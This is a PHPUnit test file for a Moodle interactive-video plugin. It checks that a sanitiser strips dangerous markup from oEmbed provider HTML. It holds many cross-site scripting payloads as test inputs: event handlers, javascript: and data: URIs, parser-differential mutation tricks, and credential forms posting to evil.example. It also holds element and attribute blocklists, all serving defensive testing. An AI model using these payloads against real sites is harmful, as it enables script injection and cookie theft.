<?php
// This file is part of Moodle - http://moodle.org/
//
// Moodle is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// Moodle is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with Moodle.  If not, see <http://www.gnu.org/licenses/>.

namespace mod_interactivevideo\local;

use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\Attributes\DataProvider;

/**
 * The cleaning of a provider's oEmbed html before the editor stores it.
 *
 * The embed shapes below follow the providers' published oEmbed formats (an iframe for YouTube, Vimeo, Spotify and
 * SoundCloud; a blockquote plus a script for X and Instagram; a video element; object and embed); the repository holds no
 * recorded provider answers to read them from.
 *
 * @package    mod_interactivevideo
 * @category   test
 * @copyright  2026 Anderson Blaine
 * @license    http://www.gnu.org/copyleft/gpl.html GNU GPL v3 or later
 */
#[CoversClass(oembed_html::class)]
final class oembed_html_test extends \advanced_testcase {
    /** @var string The attribute every iframe without a policy of its own gets. */
    private const POLICY = 'referrerpolicy="strict-origin-when-cross-origin"';

    /**
     * A script loses its element and an iframe its event handler, while the iframe and its other attributes stay.
     *
     * @return void
     */
    public function test_a_script_goes_and_the_iframe_stays(): void {
        $body = json_encode([
            'type' => 'video',
            'title' => 'Aula de revisão',
            'width' => 640,
            'height' => 360,
            'html' => '<iframe src="https://www.youtube.com/embed/abc" width="640" height="360" allow="autoplay; fullscreen"'
                . ' title="Revisão" allowfullscreen onload="steal()"></iframe><script>steal()</script>',
        ]);

        $data = json_decode(oembed_html::clean_response($body), true);

        $this->assertStringNotContainsString('<script', $data['html']);
        $this->assertStringNotContainsString('steal', $data['html']);
        $this->assertStringContainsString('<iframe src="https://www.youtube.com/embed/abc"', $data['html']);
        $this->assertStringContainsString('allow="autoplay; fullscreen"', $data['html']);
        $this->assertStringContainsString('allowfullscreen', $data['html']);
        $this->assertStringContainsString('title="Revisão"', $data['html'], 'UTF-8 kept as it is');
        $this->assertSame('Aula de revisão', $data['title']);
        $this->assertSame(640, $data['width']);
    }

    /**
     * Every vector the class docblock names is removed.
     *
     * @return void
     */
    public function test_what_runs_script_is_removed(): void {
        $html = '<a href=" java&#9;script:steal()">x</a>'
            . '<iframe srcdoc="&lt;script&gt;steal()&lt;/script&gt;" src="https://player.vimeo.com/video/1"></iframe>'
            . '<img src="https://example.com/a.png" ONERROR="steal()">'
            . '<object data="javascript:steal()"></object><embed src="VBScript:steal"><base href="https://evil.example/">'
            . '<meta http-equiv="refresh" content="0;url=https://evil.example/">'
            . '<svg><a xlink:href="javascript:steal()">y</a></svg>';

        $clean = oembed_html::clean($html);

        $this->assertStringNotContainsString('steal', $clean);
        $this->assertStringNotContainsString('evil.example', $clean);
        $this->assertStringNotContainsString('srcdoc', $clean);
        $this->assertStringContainsString('src="https://player.vimeo.com/video/1"', $clean);
        $this->assertStringContainsString('<img src="https://example.com/a.png">', $clean);
    }

    /**
     * Raw text and foreign content, which libxml and a browser read differently, go with their content: an img that
     * libxml takes for the text of a style inside svg or math never reaches the output; and so do link and style.
     *
     * @return void
     */
    public function test_containers_the_parsers_read_differently_go(): void {
        foreach (
            [
                '<svg><style><img src=x onerror=alert(1)></style></svg>',
                '<math><mtext><style><img src=x onerror=alert(1)></style></mtext></math>',
                '<noscript><img src=x onerror=alert(1)></noscript>',
                '<template><img src=x onerror=alert(1)></template>',
                '<title><img src=x onerror=alert(1)></title>',
                '<textarea><img src=x onerror=alert(1)></textarea>',
                '<xmp><img src=x onerror=alert(1)></xmp>',
                '<noembed><img src=x onerror=alert(1)></noembed>',
                '<noframes><img src=x onerror=alert(1)></noframes>',
                '<plaintext><img src=x onerror=alert(1)>',
            ] as $payload
        ) {
            $clean = oembed_html::clean('<p>before</p>' . $payload);
            $this->assertStringNotContainsString('onerror', $clean, $payload);
            $this->assertStringNotContainsString('<img', $clean, $payload);
            $this->assertStringContainsString('<p>before</p>', $clean, 'the rest stays: ' . $payload);
        }

        $clean = oembed_html::clean('<link rel="import" href="https://evil.example/x.html">'
            . '<style>@import url(https://evil.example/x.css);</style><iframe src="https://player.vimeo.com/video/1"></iframe>');
        $this->assertStringNotContainsString('evil.example', $clean);
        $this->assertStringNotContainsString('<link', $clean);
        $this->assertStringNotContainsString('<style', $clean);
        $this->assertStringContainsString(
            '<iframe src="https://player.vimeo.com/video/1" referrerpolicy="strict-origin-when-cross-origin"></iframe>',
            $clean
        );
    }

    /**
     * The embeds that are not a lone iframe come through: a blockquote (its loader script, class and style go), a video
     * with its sources.
     *
     * @return void
     */
    public function test_other_embed_shapes_are_kept(): void {
        $blockquote = '<blockquote class="instagram-media" style="max-width:540px; min-width:326px;">'
            . '<a href="https://www.instagram.com/p/abc/">A post</a></blockquote>'
            . '<script async src="//www.instagram.com/embed.js"></script>';
        $clean = oembed_html::clean($blockquote);
        $this->assertStringContainsString(
            '<blockquote><a href="https://www.instagram.com/p/abc/">A post</a></blockquote>',
            $clean,
            'the element and its content stay without the provider\'s class and style'
        );
        $this->assertStringNotContainsString('<script', $clean);

        $blockquote = '<blockquote class="twitter-tweet"><p lang="en">Hello</p>&mdash; Someone '
            . '<a href="https://twitter.com/x/status/1">May 1, 2026</a></blockquote>'
            . '<script async src="https://platform.twitter.com/widgets.js" charset="utf-8"></script>';
        $clean = oembed_html::clean($blockquote);
        $this->assertStringContainsString('<blockquote><p lang="en">Hello</p>', $clean);
        $this->assertStringContainsString('href="https://twitter.com/x/status/1"', $clean);
        $this->assertStringNotContainsString('<script', $clean);

        $video = '<video controls width="640" poster="https://cdn.example/p.jpg">'
            . '<source src="https://cdn.example/v.mp4" type="video/mp4"></video>';
        $clean = oembed_html::clean($video);
        $this->assertStringContainsString('<video controls width="640" poster="https://cdn.example/p.jpg">', $clean);
        $this->assertStringContainsString('<source src="https://cdn.example/v.mp4" type="video/mp4">', $clean);
    }

    /**
     * Elements that submit or embed an active document go with their content, in the middle of text that stays.
     *
     * @return void
     */
    public function test_forms_controls_and_plugins_go_with_their_content(): void {
        $inputs = [
            '<form action="https://evil.example/steal" method="post"><input name="password" type="password"></form>',
            '<input formaction="https://evil.example/steal" type="submit" value="Sign in">',
            '<button formaction="https://evil.example/steal">Sign in</button>',
            '<select><option>one</option></select><textarea>text</textarea>',
            '<object data="https://cdn.example/a.swf" type="application/x-shockwave-flash"><p>inside</p></object>',
            '<embed src="https://cdn.example/a.swf">',
            '<applet code="A.class"></applet><frameset><frame src="https://evil.example/"></frameset>',
            '<portal src="https://evil.example/"></portal>',
        ];
        foreach ($inputs as $input) {
            $clean = oembed_html::clean('<p>kept</p>' . $input);
            $this->assertSame('<p>kept</p>', $clean, $input);
        }
        $this->assertStringContainsString(
            'src="https://player.vimeo.com/video/1"',
            oembed_html::clean('<form action="https://evil.example/">'
                . '<iframe src="https://player.vimeo.com/video/1"></iframe></form>'
                . '<iframe src="https://player.vimeo.com/video/1"></iframe>'),
            'the control: an iframe outside the form stays'
        );
    }

    /**
     * Every address attribute that loads or posts names an absolute http(s) address; srcset and ping check each address.
     *
     * @return void
     */
    public function test_more_address_attributes_are_checked(): void {
        $removed = [
            '<a href="https://example.com/" ping="https://a.example/p javascript:steal()" title="x">a</a>' => 'ping=',
            '<video poster="data:image/png;base64,AAAA" title="x"></video>' => 'poster=',
            '<video poster="/pluginfile.php/1/p.png" title="x"></video>' => 'poster=',
            '<img srcset="https://a.example/a.png 1x, javascript:steal() 2x" title="x">' => 'srcset=',
            '<img srcset="https://a.example/a.png 1x, data:image/png;base64,AAAA 2x" title="x">' => 'srcset=',
            '<img srcset="/local.png 1x" title="x">' => 'srcset=',
            '<img srcset="https://a.example/a.png 1x,/local.png 2x" title="x">' => 'srcset=',
            '<blockquote cite="/x" title="x">q</blockquote>' => 'cite=',
            '<img longdesc="javascript:steal()" title="x">' => 'longdesc=',
            '<table background="data:image/png;base64,AAAA" title="x"></table>' => 'background=',
            '<div action="https://evil.example/" title="x"></div>' => 'action=',
            '<div formaction="mailto:a@example.com" title="x"></div>' => 'formaction=',
        ];
        foreach ($removed as $input => $attribute) {
            $clean = oembed_html::clean($input);
            $this->assertStringNotContainsString($attribute, $clean, $input);
            $this->assertStringContainsString('title="x"', $clean, 'the element stays: ' . $input);
            $this->assertStringNotContainsString('steal', $clean, $input);
        }

        $kept = [
            '<video poster="https://cdn.example/p.jpg"></video>' => 'poster="https://cdn.example/p.jpg"',
            '<img srcset="https://a.example/a.png 1x, //b.example/b.png 2x">'
                => 'srcset="https://a.example/a.png 1x, //b.example/b.png 2x"',
            '<img srcset="https://a.example/a.png">' => 'srcset="https://a.example/a.png"',
            '<a href="https://example.com/" ping="https://a.example/p https://b.example/q">a</a>'
                => 'ping="https://a.example/p https://b.example/q"',
            '<blockquote cite="https://example.com/q">q</blockquote>' => 'cite="https://example.com/q"',
        ];
        foreach ($kept as $input => $attribute) {
            $this->assertStringContainsString($attribute, oembed_html::clean($input), $input);
        }
    }

    /**
     * A name attribute is removed from every element, whatever its case.
     *
     * @return void
     */
    public function test_name_attributes_are_removed(): void {
        $clean = oembed_html::clean(
            '<img name="cookie" src="https://a.example/a.png" alt="a"><a NAME="location" href="https://a.example/">x</a>'
            . '<iframe Name="body" src="https://a.example/"></iframe>'
        );
        $this->assertStringNotContainsStringIgnoringCase('name=', $clean);
        $this->assertStringContainsString('alt="a"', $clean, 'the other attributes stay');
        $this->assertStringContainsString('href="https://a.example/"', $clean);
    }

    /**
     * An iframe keeps only the allow directives of the allowlist, and gets a referrer policy when it had none.
     *
     * @return void
     */
    public function test_iframe_permissions_are_narrowed(): void {
        $clean = oembed_html::clean(
            '<iframe src="https://a.example/" allow="camera; microphone; autoplay" sandbox="allow-scripts"></iframe>'
        );
        $this->assertStringContainsString('allow="autoplay"', $clean);
        $this->assertStringNotContainsString('camera', $clean);
        $this->assertStringNotContainsString('microphone', $clean);
        $this->assertStringContainsString('sandbox="allow-scripts"', $clean, 'sandbox is kept as given');
        $this->assertStringContainsString('referrerpolicy="strict-origin-when-cross-origin"', $clean);

        $clean = oembed_html::clean(
            '<iframe src="https://a.example/" allow="Geolocation *; USB; clipboard-read; clipboard-write"></iframe>'
        );
        $this->assertStringContainsString('allow="clipboard-write"', $clean);
        $this->assertStringNotContainsStringIgnoringCase('geolocation', $clean);
        $this->assertStringNotContainsStringIgnoringCase('usb', $clean);
        $this->assertStringNotContainsString('clipboard-read', $clean);

        $clean = oembed_html::clean('<iframe src="https://a.example/" allow="camera; geolocation"></iframe>');
        $this->assertStringNotContainsString('allow=', $clean, 'an allow with nothing left is removed');

        $all = implode('; ', oembed_html::ALLOWED_FEATURES);
        $this->assertStringContainsString(
            'allow="' . $all . '"',
            oembed_html::clean('<iframe src="https://a.example/" allow="' . $all . '"></iframe>'),
            'the control: every allowlisted feature stays'
        );
        $this->assertStringContainsString(
            'referrerpolicy="no-referrer"',
            oembed_html::clean('<iframe src="https://a.example/" referrerpolicy="no-referrer"></iframe>'),
            'a policy the provider gave is kept'
        );
    }

    /**
     * A provider's referrer policy survives only when it sends no more than the origin of this site.
     *
     * Change that must make it fail: keep any referrerpolicy the provider wrote.
     *
     * @param string $given The attribute the provider wrote, or an empty string for none.
     * @param string $expected The policy the cleaned iframe carries.
     */
    #[DataProvider('referrer_policies')]
    public function test_a_leaking_referrer_policy_is_replaced(string $given, string $expected): void {
        $clean = oembed_html::clean('<iframe src="https://a.example/" ' . $given . '></iframe>');
        $this->assertStringContainsString('referrerpolicy="' . $expected . '"', $clean);
        $this->assertSame(1, substr_count($clean, 'referrerpolicy='));
    }

    /**
     * Policies as providers write them.
     *
     * @return array[] Given attribute, expected policy.
     */
    public static function referrer_policies(): array {
        return [
            'unsafe-url' => ['referrerpolicy="unsafe-url"', 'strict-origin-when-cross-origin'],
            'no-referrer-when-downgrade' => ['referrerpolicy="no-referrer-when-downgrade"', 'strict-origin-when-cross-origin'],
            'origin-when-cross-origin' => ['referrerpolicy="origin-when-cross-origin"', 'strict-origin-when-cross-origin'],
            'unknown' => ['referrerpolicy="bogus"', 'strict-origin-when-cross-origin'],
            'empty' => ['referrerpolicy=""', 'strict-origin-when-cross-origin'],
            'missing' => ['', 'strict-origin-when-cross-origin'],
            'no-referrer' => ['referrerpolicy="no-referrer"', 'no-referrer'],
            'same-origin' => ['referrerpolicy="same-origin"', 'same-origin'],
            'strict-origin' => ['referrerpolicy="strict-origin"', 'strict-origin'],
            'strict-origin-when-cross-origin' => [
                'referrerpolicy="strict-origin-when-cross-origin"',
                'strict-origin-when-cross-origin',
            ],
            'case and spaces' => ['referrerpolicy=" No-Referrer "', 'no-referrer'],
            'case unsafe' => ['referrerpolicy="UNSAFE-URL"', 'strict-origin-when-cross-origin'],
        ];
    }

    /**
     * A referrer policy on an image or a link is held to the iframe's list; a safe one stays.
     *
     * Change that must make it fail: restrict the policy on iframes only.
     */
    public function test_a_leaking_referrer_policy_is_replaced_on_any_element(): void {
        $clean = oembed_html::clean('<img src="https://a.example/i.png" referrerpolicy="unsafe-url" alt="i">'
            . '<a href="https://a.example/" referrerpolicy="no-referrer-when-downgrade">l</a>');
        $this->assertStringNotContainsString('unsafe-url', $clean);
        $this->assertStringNotContainsString('no-referrer-when-downgrade', $clean);
        $this->assertSame(2, substr_count($clean, 'referrerpolicy="strict-origin-when-cross-origin"'));
        $this->assertStringContainsString(
            'referrerpolicy="no-referrer"',
            oembed_html::clean('<img src="https://a.example/i.png" referrerpolicy="no-referrer" alt="i">'),
            'the control: a safe policy stays'
        );
        $this->assertStringNotContainsString(
            'referrerpolicy',
            oembed_html::clean('<img src="https://a.example/i.png" alt="i">'),
            'an image without a policy gets none'
        );
    }

    /**
     * Elements that draw over the page or navigate by region are removed with their content; the control stays.
     *
     * Change that must make it fail: delete dialog, fencedframe, map or area from REMOVED_ELEMENTS.
     *
     * @param string $element The element name.
     */
    #[DataProvider('removed_elements')]
    public function test_surface_elements_are_removed(string $element): void {
        $clean = oembed_html::clean('<div title="keep"><' . $element . '>inner</' . $element . '></div>'
            . '<blockquote title="control">text</blockquote>');
        $this->assertStringNotContainsString('<' . $element, $clean);
        if ($element !== 'area') {
            // Area is a void element: its "content" is a sibling text node, not a child.
            $this->assertStringNotContainsString('inner', $clean);
        }
        $this->assertStringContainsString('<blockquote title="control">text</blockquote>', $clean);
    }

    /**
     * The elements added to the blocklist.
     *
     * @return array[] One element per row.
     */
    public static function removed_elements(): array {
        return ['dialog' => ['dialog'], 'fencedframe' => ['fencedframe'], 'map' => ['map'], 'area' => ['area']];
    }

    /**
     * Attributes that drive the page or edit the markup are removed from every element; the other attributes stay.
     *
     * Change that must make it fail: delete the attribute from PAGE_HOOK_ATTRIBUTES.
     *
     * @param string $attribute The attribute name.
     */
    #[DataProvider('page_driving_attributes')]
    public function test_page_driving_attributes_are_removed(string $attribute): void {
        $clean = oembed_html::clean(
            '<blockquote ' . $attribute . '="x" title="keep">t</blockquote>'
            . '<iframe src="https://a.example/" ' . strtoupper($attribute) . '="x" title="keep2"></iframe>'
        );
        $this->assertStringNotContainsStringIgnoringCase($attribute . '=', $clean);
        $this->assertStringContainsString('title="keep"', $clean);
        $this->assertStringContainsString('title="keep2"', $clean);
    }

    /**
     * The attributes added to the page hooks.
     *
     * @return array[] One attribute per row.
     */
    public static function page_driving_attributes(): array {
        $rows = [];
        foreach (
            [
                'popover', 'popovertarget', 'popovertargetaction', 'command', 'commandfor', 'contenteditable', 'autofocus',
                'for', 'form',
            ] as $name
        ) {
            $rows[$name] = [$name];
        }
        return $rows;
    }

    /**
     * A link keeps its href only when it names a host: a path of this site would act on the viewer's session.
     *
     * Change that must make it fail: delete href from ABSOLUTE_URL_ATTRIBUTES.
     */
    public function test_a_relative_href_is_removed(): void {
        foreach (['/login/logout.php?sesskey=x', 'page.php', '?a=1', '#top', ''] as $href) {
            $clean = oembed_html::clean('<a href="' . $href . '" title="t">x</a>');
            $this->assertStringNotContainsString('href=', $clean, $href);
            $this->assertStringContainsString('title="t"', $clean);
        }
        $this->assertStringContainsString('href="https://a.example/p"', oembed_html::clean('<a href="https://a.example/p">x</a>'));
    }

    /**
     * An answer that is not a JSON object is no answer, and one without html is passed on as it is.
     *
     * @return void
     */
    public function test_answers_without_html(): void {
        $this->assertSame('', oembed_html::clean_response('<html>not json</html>'));
        $this->assertSame('', oembed_html::clean_response(''));
        $this->assertSame(['type' => 'photo', 'url' => 'https://example.com/a.jpg'], json_decode(oembed_html::clean_response(
            '{"type":"photo","url":"https://example.com/a.jpg"}'
        ), true));
    }

    /**
     * Comments and processing instructions go: libxml and a browser end them in different places.
     *
     * "<!-->" and "<!--->" are whole comments to a browser, which then builds the img after them, and a comment to
     * libxml up to the next "-->"; "<?...>" is a comment to a browser up to the first ">".
     *
     * @return void
     */
    public function test_comments_and_processing_instructions_go(): void {
        foreach (
            [
                '<!--><img src=x onerror=alert(1)>-->',
                '<!---><img src=x onerror=alert(1)>-->',
                '<!-- <img src=x onerror=alert(1)> -->',
                '<p><!--><img src=x onerror=alert(1)>--></p>',
            ] as $payload
        ) {
            $clean = oembed_html::clean('<p>before</p>' . $payload);
            $this->assertStringNotContainsString('onerror', $clean, $payload);
            $this->assertStringNotContainsString('<!--', $clean, $payload);
            $this->assertStringContainsString('<p>before</p>', $clean, 'the rest stays: ' . $payload);
        }

        $clean = oembed_html::clean('<p>before</p><?php echo 1; ?><iframe src="https://player.vimeo.com/video/1"></iframe>');
        $this->assertStringNotContainsString('<?', $clean);
        $this->assertStringNotContainsString('echo', $clean);
        $this->assertStringContainsString(
            '<iframe src="https://player.vimeo.com/video/1" referrerpolicy="strict-origin-when-cross-origin"></iframe>',
            $clean
        );
    }

    /**
     * An iframe comes out empty: a browser reads its content as text up to the first "</iframe>", libxml as markup.
     *
     * @return void
     */
    public function test_an_iframe_loses_its_children(): void {
        $clean = oembed_html::clean('<iframe src="https://player.vimeo.com/video/1" width="640"><p>Fallback</p>text</iframe>');
        $this->assertSame(
            '<iframe src="https://player.vimeo.com/video/1" width="640" ' . self::POLICY . '></iframe>',
            $clean
        );

        $clean = oembed_html::clean(
            '<iframe src="https://a.example/"><!--</iframe><img src=x onerror=alert(1)>--></iframe><p>after</p>'
        );
        $this->assertStringNotContainsString('onerror', $clean);
        $this->assertStringStartsWith('<iframe src="https://a.example/" ' . self::POLICY . '></iframe>', $clean);
    }

    /**
     * An address attribute keeps only an http or https scheme; a relative or protocol-relative address stays.
     *
     * @return void
     */
    public function test_address_attributes_keep_only_http_schemes(): void {
        $clean = oembed_html::clean(
            '<iframe src="data:text/html,&lt;b&gt;x&lt;/b&gt;" title="one"></iframe>'
            . '<a href=" DA&#9;TA:text/html,x" title="two">x</a>'
            . '<video data="data:application/pdf,x" title="three"></video>'
            . '<a href="mailto:a@example.com" title="four">m</a>'
        );
        $this->assertStringNotContainsString('src=', $clean);
        $this->assertStringNotContainsString('href=', $clean);
        $this->assertStringNotContainsString('data=', $clean);
        foreach (['one', 'two', 'three', 'four'] as $title) {
            $this->assertStringContainsString('title="' . $title . '"', $clean, 'the element and its other attributes stay');
        }

        $kept = '<iframe src="//player.vimeo.com/video/1"></iframe><a href="//example.com/relative">r</a>'
            . '<a href="HTTPS://example.com/a">s</a><img src="http://example.com/a.png">'
            . '<video data="https://cdn.example/a.swf"></video>';
        $clean = oembed_html::clean($kept);
        $this->assertStringContainsString('src="//player.vimeo.com/video/1"', $clean);
        $this->assertStringContainsString('href="//example.com/relative"', $clean);
        $this->assertStringContainsString('href="HTTPS://example.com/a"', $clean);
        $this->assertStringContainsString('src="http://example.com/a.png"', $clean);
        $this->assertStringContainsString('data="https://cdn.example/a.swf"', $clean);
    }

    /**
     * Provider markup loses every class, style, id and data-* attribute, on every element, whatever their case; the
     * attributes an embed needs stay.
     *
     * The page's own delegated handlers act on class names and data-* attributes (a data-href is followed on a click),
     * and nothing of the plugin reads them from a provider.
     *
     * @return void
     */
    public function test_provider_markup_loses_page_hooks(): void {
        $clean = oembed_html::clean(
            '<div class="iv_quickform launch-report" style="position:fixed;inset:0" id="message" data-id="7"'
                . ' DATA-HREF="https://example.com/" Data-Toggle="modal" data-bs-target="#x">'
                . '<iframe src="https://player.vimeo.com/video/1" width="640" height="360" allowfullscreen'
                . ' allow="autoplay; fullscreen" title="Video" frameborder="0" class="player"'
                . ' style="border:0" id="player" data-ready="true"></iframe></div>'
        );

        foreach (['class=', 'style=', 'id=', 'data-', 'DATA-', 'Data-'] as $attribute) {
            $this->assertStringNotContainsString($attribute, $clean, $attribute);
        }
        foreach (['iv_quickform', 'position:fixed', 'message', '#x', 'player"'] as $value) {
            $this->assertStringNotContainsString($value, $clean, $value);
        }
        // The controls: what the embed needs stays as the provider wrote it.
        $this->assertSame(
            '<div><iframe src="https://player.vimeo.com/video/1" width="640" height="360" allowfullscreen'
                . ' allow="autoplay; fullscreen" title="Video" frameborder="0" referrerpolicy="strict-origin-when-cross-origin">'
                . '</iframe></div>',
            $clean
        );
    }

    /**
     * The shape of markup that reached a click handler: an element with a class the page acts on, an inline style
     * covering the page, and a data-href holding a JSON array whose one string is a script address. None of the three
     * survives, and the element's text does.
     *
     * @return void
     */
    public function test_a_clickable_overlay_loses_its_class_style_and_address(): void {
        $body = json_encode([
            'type' => 'rich',
            'html' => '<a class="iv_quickform" style="position:fixed;top:0;left:0;width:100%;height:100%"'
                . " data-href='[\"javascript:alert(document.cookie)\"]'>Watch</a>"
                . '<iframe src="https://w.soundcloud.com/player/?url=x" width="100%" height="166"></iframe>',
        ]);

        $html = json_decode(oembed_html::clean_response($body), true)['html'];

        $this->assertStringNotContainsString('iv_quickform', $html);
        $this->assertStringNotContainsString('position:fixed', $html);
        $this->assertStringNotContainsString('data-href', $html);
        $this->assertStringNotContainsString('javascript', $html);
        $this->assertStringContainsString('<a>Watch</a>', $html);
        $this->assertStringContainsString(
            '<iframe src="https://w.soundcloud.com/player/?url=x" width="100%" height="166"'
            . ' referrerpolicy="strict-origin-when-cross-origin">',
            $html
        );
    }

    /**
     * A src or data attribute must name a host: an absolute http(s) address or a protocol-relative one. A relative
     * address goes, the element and its other attributes stay; so does a relative href.
     *
     * @return void
     */
    public function test_src_and_data_name_a_host(): void {
        $removed = [
            '<iframe src="/course/view.php?id=2" title="path"></iframe>',
            '<iframe src="embed/1" title="relative"></iframe>',
            '<iframe src="?x=1" title="query"></iframe>',
            '<iframe src="" title="empty"></iframe>',
            '<iframe src="https:/evil.example/x" title="one slash"></iframe>',
            '<iframe src="https:evil.example/x" title="no slash"></iframe>',
            '<video data="/pluginfile.php/1/x.pdf" title="object"></video>',
            '<img src=" &#9;/user/profile.php" title="spaced">',
            '<img src="&sol;/evil.example/x" title="reference">',
        ];
        foreach ($removed as $input) {
            $clean = oembed_html::clean($input);
            $this->assertDoesNotMatchRegularExpression('/\s(src|data)=/', $clean, $input);
            $this->assertMatchesRegularExpression('/title="[a-z ]+"/', $clean, 'the element stays: ' . $input);
        }

        $kept = [
            '<iframe src="https://player.vimeo.com/video/1"></iframe>' => 'src="https://player.vimeo.com/video/1"',
            '<iframe src="//player.vimeo.com/video/1"></iframe>' => 'src="//player.vimeo.com/video/1"',
            '<img src="HTTP://example.com/a.png">' => 'src="HTTP://example.com/a.png"',
            '<video data="https://cdn.example/a.pdf"></video>' => 'data="https://cdn.example/a.pdf"',
            '<a href="//example.com/relative">r</a>' => 'href="//example.com/relative"',
        ];
        foreach ($kept as $input => $attribute) {
            $this->assertStringContainsString($attribute, oembed_html::clean($input), $input);
        }

        $method = new \ReflectionMethod(oembed_html::class, 'relative_address');
        $this->assertTrue($method->invoke(null, 'SRC', '/x'));
        $this->assertTrue($method->invoke(null, 'data', '&sol;/x'), 'the decoded reading is checked as well');
        $this->assertFalse($method->invoke(null, 'src', 'https://example.com/'));
        $this->assertTrue($method->invoke(null, 'href', '/login/logout.php'), 'a relative href is one of them');
        $this->assertFalse($method->invoke(null, 'href', 'https://example.com/'));
        $this->assertFalse($method->invoke(null, 'poster_unlisted', '/x'), 'an attribute that is not listed');
    }

    /**
     * Width and height are kept as finite non-negative numbers, width also as "100%", and dropped otherwise.
     *
     * The iframe content type writes them into a style attribute.
     *
     * @return void
     */
    public function test_width_and_height_become_numbers(): void {
        $decode = fn(array $answer): array => json_decode(oembed_html::clean_response(json_encode($answer)), true);

        $data = $decode(['html' => '<p>x</p>', 'width' => 640, 'height' => 360.5]);
        $this->assertSame(640, $data['width']);
        $this->assertSame(360.5, $data['height']);

        $data = $decode(['width' => ' 640 ', 'height' => '360']);
        $this->assertSame(640, $data['width'], 'a numeric string becomes a number');
        $this->assertSame(360, $data['height']);

        $data = $decode(['width' => '100%', 'height' => '100%']);
        $this->assertSame('100%', $data['width']);
        $this->assertArrayNotHasKey('height', $data, 'only the width may be 100%');

        foreach (['1" onmouseover="steal()', '1;position:fixed', '-5', '1e999', 'auto', '', true, null, [1]] as $value) {
            $data = $decode(['title' => 'Kept', 'width' => $value, 'height' => $value]);
            $this->assertArrayNotHasKey('width', $data, var_export($value, true));
            $this->assertArrayNotHasKey('height', $data, var_export($value, true));
            $this->assertSame('Kept', $data['title']);
        }
    }

    /**
     * The player's lookup passes a page (a body starting with "<") through byte for byte, cleans a JSON object and
     * empties anything else.
     *
     * @return void
     */
    public function test_a_relayed_body_is_cleaned_only_when_it_is_a_json_object(): void {
        $page = "<!DOCTYPE html><html><body><script>var x = 1;</script><img src=x onerror=alert(1)></body></html>";
        $this->assertSame($page, oembed_html::clean_json_body($page), 'a page reaches the player as it came');
        $this->assertSame('', oembed_html::clean_json_body(''));
        $this->assertSame('', oembed_html::clean_json_body('[{"html":"<img src=x onerror=alert(1)>"}]'), 'a top-level array');
        $this->assertSame('', oembed_html::clean_json_body("\n  [1]"), 'a top-level array after whitespace');

        $body = '{"title":"T","html":"<iframe src=\\"https://a.example/\\" onload=\\"steal()\\"></iframe>",'
            . '"height":"1\\" onmouseover=\\"steal()","meta":{}}';
        $clean = oembed_html::clean_json_body($body);
        $this->assertStringNotContainsString('steal', $clean);
        $data = json_decode($clean, true);
        $this->assertSame('<iframe src="https://a.example/" ' . self::POLICY . '></iframe>', $data['html']);
        $this->assertSame('T', $data['title']);
        $this->assertArrayNotHasKey('height', $data);
        $this->assertStringContainsString('"meta":{}', $clean, 'an empty object stays an object');
    }

    /**
     * A body a browser's JSON.parse reads but PHP's object decode does not is never relayed raw.
     *
     * @return void
     */
    public function test_a_json_shaped_body_php_cannot_decode_is_emptied(): void {
        $payload = '"html":"<img src=https://a.example/x onerror=alert(1)>"';
        $bodies = [
            'a NUL-named member' => '{' . $payload . ',"\u0000":1}',
            'nesting 600 levels deep' => '{' . $payload . ',"deep":' . str_repeat('[', 600) . str_repeat(']', 600) . '}',
            'a truncated object' => '{' . $payload,
        ];
        foreach ($bodies as $label => $body) {
            $clean = oembed_html::clean_json_body($body);
            $this->assertSame('', $clean, $label);
        }

        // A byte order mark, with or without whitespace, in front of an object: cleaned, not relayed.
        foreach (["\xEF\xBB\xBF{", "\xEF\xBB\xBF \n\t{"] as $prefix) {
            $clean = oembed_html::clean_json_body($prefix . $payload . '}');
            $this->assertStringNotContainsString('onerror', $clean);
            $this->assertSame('<img src="https://a.example/x">', json_decode($clean, true)['html']);
        }

        // Invalid UTF-8 is substituted, not a reason to relay the body raw.
        $clean = oembed_html::clean_json_body("{\"title\":\"a\xFFb\"," . $payload . '}');
        $this->assertStringNotContainsString('onerror', $clean);
        $this->assertSame("a\u{FFFD}b", json_decode($clean, true)['title']);

        $this->assertSame('', oembed_html::clean_json_body("\xEF\xBB\xBF[1]"), 'an array after a byte order mark');
    }

    /**
     * Every character JavaScript's trim() strips is stripped before the kind of body is decided, so an object behind any
     * of them is cleaned, never relayed raw; a page behind them is still a page, and text that is neither is emptied.
     *
     * Change that must make it fail: decide the kind of body after ASCII white space only, or relay anything that does
     * not start with "{" or "[".
     *
     * @return void
     */
    public function test_unicode_white_space_does_not_hide_an_object(): void {
        $payload = '{"html":"<img src=https://a.example/x onerror=alert(1)>"}';
        $spaces = [
            "\u{0009}", "\u{000A}", "\u{000B}", "\u{000C}", "\u{000D}", "\u{0020}", "\u{00A0}", "\u{1680}", "\u{2000}",
            "\u{2005}", "\u{200A}", "\u{2028}", "\u{2029}", "\u{202F}", "\u{205F}", "\u{3000}", "\u{FEFF}",
        ];
        foreach ($spaces as $space) {
            $label = sprintf('U+%04X', \core_text::utf8ord($space));
            $clean = oembed_html::clean_json_body($space . $space . $payload);
            $this->assertStringNotContainsString('onerror', $clean, $label);
            $this->assertSame('<img src="https://a.example/x">', json_decode($clean, true)['html'], $label);
            $this->assertSame(
                '<img src="https://a.example/x">',
                json_decode(oembed_html::clean_response($space . $payload), true)['html'],
                $label
            );
        }

        $page = "\u{00A0}\u{2028}<!DOCTYPE html><html></html>";
        $this->assertSame($page, oembed_html::clean_json_body($page), 'a page after Unicode white space');
        $this->assertTrue(oembed_html::is_page_shaped($page));
        $this->assertFalse(oembed_html::is_page_shaped("\u{00A0}" . $payload));

        // Neither a page nor an object: no player reads it, so it is no answer. U+0085 and U+180E are not white space to
        // trim(), so they are not stripped either.
        $this->assertSame('', oembed_html::clean_json_body('Not found'));
        $this->assertSame('', oembed_html::clean_json_body("\u{0085}<html></html>"));
        $this->assertSame('', oembed_html::clean_json_body("\u{180E}" . $payload));
        // Invalid UTF-8 in front is read as a browser reads it, a replacement character, which is not white space.
        $this->assertSame('', oembed_html::clean_json_body("\xFF<html></html>"));
    }

    /**
     * An html member that is not a string is dropped; every reader of it expects a string.
     *
